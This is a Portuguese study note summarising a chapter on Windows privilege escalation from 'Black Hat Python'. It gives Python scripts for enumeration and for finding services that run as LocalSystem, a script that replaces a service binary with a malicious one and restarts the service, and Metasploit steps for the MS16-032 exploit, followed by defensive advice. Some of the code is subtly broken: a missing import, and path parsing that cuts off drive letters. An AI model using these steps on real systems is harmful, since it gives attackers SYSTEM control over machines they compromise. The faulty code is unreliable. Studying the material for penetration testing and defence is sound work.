---
tipo: referência
notion_id: 1c3b843c69aa8103b1bac3eff4409699
fonte_url: https://app.notion.com/p/1c3b843c69aa8103b1bac3eff4409699
titulo_original: Capítulo 10 - Elevação de Privilégios no Windows
caminho_original:
- GDS Defence
- Conteúdo
- 'Biblioteca '
- Biblioteca
- Black Hat Python
- Capítulos
tags_originais: []
ultima_edicao_origem: '2025-03-27T17:46:52.322Z'
tags:
- area/programacao-e-automacao
- tipo/referencia
- origem/gds-defence
- tecnologia/windows
- estudo/capitulo
- tema/sistemas-operacionais
- tecnologia/python
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Biblioteca/Biblioteca/Black Hat Python/Capítulos/Capítulo 10 - Elevação de Privilégios no Windows 1c3b843c69aa8103b1bac3eff4409699.md
cobertura_conteudo: completa
responsavel: gds_area_04
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
areas_de_origem:
- 03 - Sistemas e endpoints
papel_estudo: capitulo
obra: Black Hat Python
capitulo: 10
areas_relacionadas:
- area/sistemas-e-endpoints
ordem_leitura: 20
---
# 10 - Elevação de Privilégios no Windows

[[04 - Programação e automação/Livros/Black Hat Python/00 - Índice - Black Hat Python|Black Hat Python]]  ·  [[04 - Programação e automação/Livros/Black Hat Python/09 - Espionagem de Rede com Scapy|← Anterior]]  ·  [[04 - Programação e automação/Livros/Black Hat Python/11 - Automatizando a Análise de Memória com o Volatility|Próximo →]]

Capítulo: 10
Tópico: Privilégios

# **Capítulo 10: Elevação de Privilégios no Windows**

Depois de comprometer um sistema, um dos principais objetivos do invasor é obter privilégios mais altos — ou seja, ganhar acesso de administrador. Isso é conhecido como *elevação de privilégios* e permite que o invasor tenha controle total sobre o sistema, seja para instalar backdoors, modificar configurações de segurança, ou acessar dados críticos.

Neste capítulo, vamos explorar algumas técnicas de elevação de privilégios em sistemas Windows. Veremos como identificar possíveis vulnerabilidades que podem ser exploradas e implementaremos alguns scripts para automatizar parte desse processo.

## **Objetivos deste capítulo:**

- Entender como funciona a elevação de privilégios no Windows.
- Explorar técnicas comuns de elevação de privilégios.
- Implementar scripts para identificar vulnerabilidades de elevação de privilégios.

## **Entendendo a Elevação de Privilégios**

Existem várias formas de conseguir elevação de privilégios no Windows. Algumas envolvem explorar vulnerabilidades em serviços ou drivers que estão sendo executados com privilégios elevados. Outras exploram configurações incorretas no sistema que permitem a execução de código com direitos administrativos. Abaixo estão alguns dos métodos mais comuns usados por atacantes para conseguir privilégios de administrador em sistemas Windows:

1. **Exploração de Vulnerabilidades em Serviços**: Serviços mal configurados ou vulneráveis podem permitir a execução de código com privilégios elevados.
2. **Falhas de Controle de Acesso**: Configurações de permissões fracas ou incorretas em arquivos e diretórios podem permitir a um usuário de baixo privilégio substituir arquivos críticos do sistema.
3. **Falhas de Configuração de Software**: Alguns softwares são configurados de maneira insegura e podem ser explorados para executar código com privilégios elevados.

## **Enumerando Informações Críticas no Sistema**

Antes de tentar elevar privilégios, o primeiro passo é realizar a enumeração do sistema comprometido. Precisamos coletar informações sobre:

- O usuário atual.
- Serviços que estão sendo executados.
- Programas instalados.
- Versão do sistema operacional.

O seguinte script Python usa comandos do Windows para coletar essas informações e exibi-las:

```python
import os

def system_info():
    print("[*] Informações do Sistema:")

    # Exibe o nome do computador e do usuário atual
    os.system("whoami")

    # Exibe a versão do Windows
    os.system("systeminfo | findstr /B /C:\"OS Name\" /C:\"OS Version\"")

    # Exibe os serviços em execução
    os.system("net start")

    # Exibe programas instalados
    os.system("wmic product get name,version")

system_info()
```

Neste código:

- **`whoami`** exibe o nome do usuário e do computador.
- **`systeminfo`** exibe a versão do Windows.
- **`net start`** lista todos os serviços atualmente em execução.
- **`wmic product get name,version`** lista os programas instalados no sistema.

Essas informações são cruciais para identificar potenciais vulnerabilidades que podem ser exploradas para a elevação de privilégios.

## **Explorando Serviços Vulneráveis**

Muitos serviços em execução em um sistema Windows podem ser configurados para rodar com altos privilégios (como `NT AUTHORITY\SYSTEM`). No entanto, se um serviço estiver mal configurado, ele pode permitir que um invasor troque o binário ou manipule o caminho do serviço, resultando na execução de código com privilégios elevados.

## **Identificando Serviços Vulneráveis**

Aqui está um script que usa o comando `sc qc` para identificar serviços no sistema que podem ser configurados de maneira insegura, como aqueles que rodam como `LocalSystem` e têm permissões de gravação em seus diretórios de execução:

```python
import os
import re

def find_vulnerable_services():
    print("[*] Verificando serviços vulneráveis...")

    # Executa o comando para listar todos os serviços
    services = os.popen("sc query state= all").read()

    # Filtra os serviços que rodam como LocalSystem
    for service in services.split("\n"):
        if "SERVICE_NAME" in service:
            service_name = service.split(":")[1].strip()
            config_info = os.popen(f"sc qc {service_name}").read()
            if "LocalSystem" in config_info:
                print(f"[+] Serviço vulnerável encontrado: {service_name}")
                # Verifica as permissões do diretório do serviço
                binary_path = re.findall(r"BINPATH.*", config_info)
                if binary_path:
                    binary_path = binary_path[0].split(":")[1].strip()
                    print(f"    Caminho do binário: {binary_path}")
                    # Verifica as permissões do binário
                    os.system(f"icacls {binary_path}")

find_vulnerable_services()
```

Neste código:

- **`sc query state= all`** lista todos os serviços no sistema.
- **`sc qc <service_name>`** exibe a configuração de um serviço específico, incluindo o caminho para o binário que o serviço executa.
- **`icacls <binary_path>`** verifica as permissões do arquivo binário do serviço, ajudando a identificar se o diretório ou o arquivo pode ser modificado por usuários não privilegiados.

## **Abusando de Serviços Vulneráveis**

Uma vez que um serviço vulnerável seja identificado, o próximo passo é substituir o binário que ele executa por um binário malicioso. Se o serviço for configurado para rodar como `NT AUTHORITY\SYSTEM`, o código malicioso será executado com os mais altos privilégios no sistema.

Aqui está um exemplo de como substituir o binário de um serviço vulnerável e reiniciá-lo:

```python
import os
import shutil

def exploit_service(service_name, malicious_binary_path):
    print(f"[*] Explorando o serviço: {service_name}")

    # Obtém as informações de configuração do serviço
    config_info = os.popen(f"sc qc {service_name}").read()
    binary_path = re.findall(r"BINPATH.*", config_info)
    if binary_path:
        binary_path = binary_path[0].split(":")[1].strip()
        print(f"    Caminho do binário: {binary_path}")

        # Substitui o binário do serviço pelo binário malicioso
        shutil.copy(malicious_binary_path, binary_path)
        print("[+] Binário malicioso copiado com sucesso!")

        # Reinicia o serviço
        os.system(f"net stop {service_name}")
        os.system(f"net start {service_name}")
        print("[+] Serviço reiniciado com sucesso!")

# Exemplo de uso: substituindo o binário de um serviço
exploit_service("NomeDoServico", "C:\\caminho\\para\\binario_malicioso.exe")
```

Neste código:

- **`shutil.copy()`** copia o binário malicioso para o caminho do binário do serviço.
- **`net stop` e `net start`** param e reiniciam o serviço, fazendo com que o binário malicioso seja executado.

## **Explorando Software Vulnerável**

Além de serviços vulneráveis, softwares instalados também podem ser explorados para conseguir elevação de privilégios. Programas que têm permissões fracas em seus diretórios de instalação podem permitir que um atacante substitua arquivos executáveis ou DLLs, obtendo privilégios elevados.

O seguinte script automatiza a busca por softwares instalados que têm permissões fracas:

```python
import os

def check_weak_permissions():
    print("[*] Verificando permissões fracas em softwares instalados...")

    # Lista todos os softwares instalados
    software_list = os.popen("wmic product get name").read()

    for software in software_list.split("\n"):
        software = software.strip()
        if software:
            # Verifica as permissões do diretório do software
            print(f"Verificando: {software}")
            dir_info = os.popen(f"wmic product where name='{software}' get InstallLocation").read()
            if dir_info.strip():
                install_dir = dir_info.split("\n")[1].strip()
                if install_dir:
                    print(f"    Diretório de instalação: {install_dir}")
                    os.system(f"icacls {install_dir}")

check_weak_permissions()
```

Neste código:

- **`wmic product get name`** lista todos os softwares instalados no sistema.
- **`wmic product where name='<software>' get InstallLocation`** exibe o diretório de instalação do software.
- **`icacls <install_dir>`** verifica as permissões do diretório de instalação do software para detectar permissões fracas.

## **Elevando Privilégios com Exploits Conhecidos**

Às vezes, você pode encontrar uma vulnerabilidade conhecida no sistema operacional ou em um serviço de software que pode ser explorada para ganhar privilégios elevados. Existem várias ferramentas e repositórios que mantêm uma lista de exploits para diferentes versões do Windows.

Um dos mais famosos repositórios é o **Metasploit Framework**, que contém uma ampla gama de exploits para elevação de privilégios. O seguinte comando pode ser usado para buscar exploits de elevação de privilégios.

Um dos recursos mais populares para identificar e explorar vulnerabilidades em sistemas Windows é o **Metasploit Framework**. Ele contém uma ampla gama de módulos de exploit, incluindo muitos para elevação de privilégios. Aqui está um exemplo de como usar o Metasploit para encontrar e explorar vulnerabilidades conhecidas:

## **Usando o Metasploit para Encontrar Exploits de Elevação de Privilégios**

No Metasploit, você pode realizar uma busca por exploits de elevação de privilégios específicos para Windows. Use o seguinte comando no console do Metasploit:

```bash
search type:exploit platform:windows priv
```

Esse comando retorna uma lista de exploits relacionados à elevação de privilégios para sistemas Windows. Você pode escolher um exploit específico e configurá-lo para seu alvo.

## **Exemplo: Exploit de Elevação de Privilégios no Windows 7**

Suponha que você encontrou uma máquina Windows 7 vulnerável a uma falha de elevação de privilégios. Um exploit comum para este tipo de sistema é o **MS16-032**, uma vulnerabilidade conhecida no Windows 7 que permite elevação de privilégios através de falhas no controle de tokens de acesso.

Aqui estão os passos para usar esse exploit no Metasploit:

1. **Carregar o Exploit**:
Primeiro, você carrega o exploit MS16-032 no Metasploit com o seguinte comando:
    
    ```bash
    use exploit/windows/local/ms16_032_secondary_logon_handle_privesc
    ```
    
2. **Configurar a Sessão**:
Depois de carregar o módulo de exploit, você precisa configurar a sessão de uma máquina previamente comprometida. Por exemplo, se você tem uma sessão ativa em uma máquina comprometida, pode configurar o ID da sessão:
    
    ```bash
    set session 1
    ```
    
3. **Executar o Exploit**:
Com o exploit configurado, você pode executá-lo:
    
    ```bash
    run
    ```
    
    Se o exploit for bem-sucedido, você terá uma nova sessão com privilégios elevados (NT AUTHORITY\SYSTEM).
    

Esse é apenas um exemplo de como o Metasploit pode ser usado para explorar vulnerabilidades conhecidas em sistemas Windows.

## **Protegendo-se Contra a Elevação de Privilégios**

Embora tenhamos explorado como identificar e explorar vulnerabilidades de elevação de privilégios, é essencial entender como proteger sistemas contra essas técnicas. Aqui estão algumas boas práticas que podem ajudar a prevenir elevações de privilégios:

1. **Manter o Sistema Atualizado**: A maioria das vulnerabilidades exploráveis para elevação de privilégios são corrigidas em atualizações de segurança. Certifique-se de que os sistemas estejam sempre atualizados com os últimos patches.
2. **Aplicar Princípios de Mínimos Privilégios**: Garanta que os usuários tenham apenas os privilégios necessários para executar suas funções. Evite conceder privilégios de administrador a contas que não precisam deles.
3. **Configurar Corretamente Serviços e Softwares**: Verifique a configuração de serviços e softwares instalados para garantir que não tenham permissões excessivas ou configuradas de maneira insegura.
4. **Auditar Regularmente Permissões de Arquivos e Diretórios**: Use ferramentas como o `icacls` no Windows para revisar e ajustar permissões de arquivos e diretórios, evitando que usuários não privilegiados modifiquem arquivos críticos do sistema.
5. **Utilizar Software de Monitoramento e Detecção de Intrusão**: Ferramentas que monitoram a atividade do sistema em tempo real podem ajudar a detectar tentativas de elevação de privilégios, especialmente quando combinadas com políticas de registro e monitoramento de eventos.

### **Conclusão**

Neste capítulo, exploramos técnicas de elevação de privilégios no Windows e como essas técnicas podem ser usadas para comprometer um sistema. Vimos como realizar a enumeração de informações críticas do sistema, identificar serviços vulneráveis, abusar de software mal configurado e usar exploits conhecidos para ganhar acesso de administrador.

A elevação de privilégios é uma etapa crítica em muitos ataques, pois oferece ao atacante controle total sobre a máquina comprometida. No entanto, também vimos que há várias maneiras de proteger os sistemas contra esses ataques, mantendo-os atualizados e aplicando boas práticas de segurança.

Nos próximos capítulos, continuaremos explorando técnicas avançadas para comprometer sistemas e redes, além de desenvolver novas ferramentas para testes de penetração.
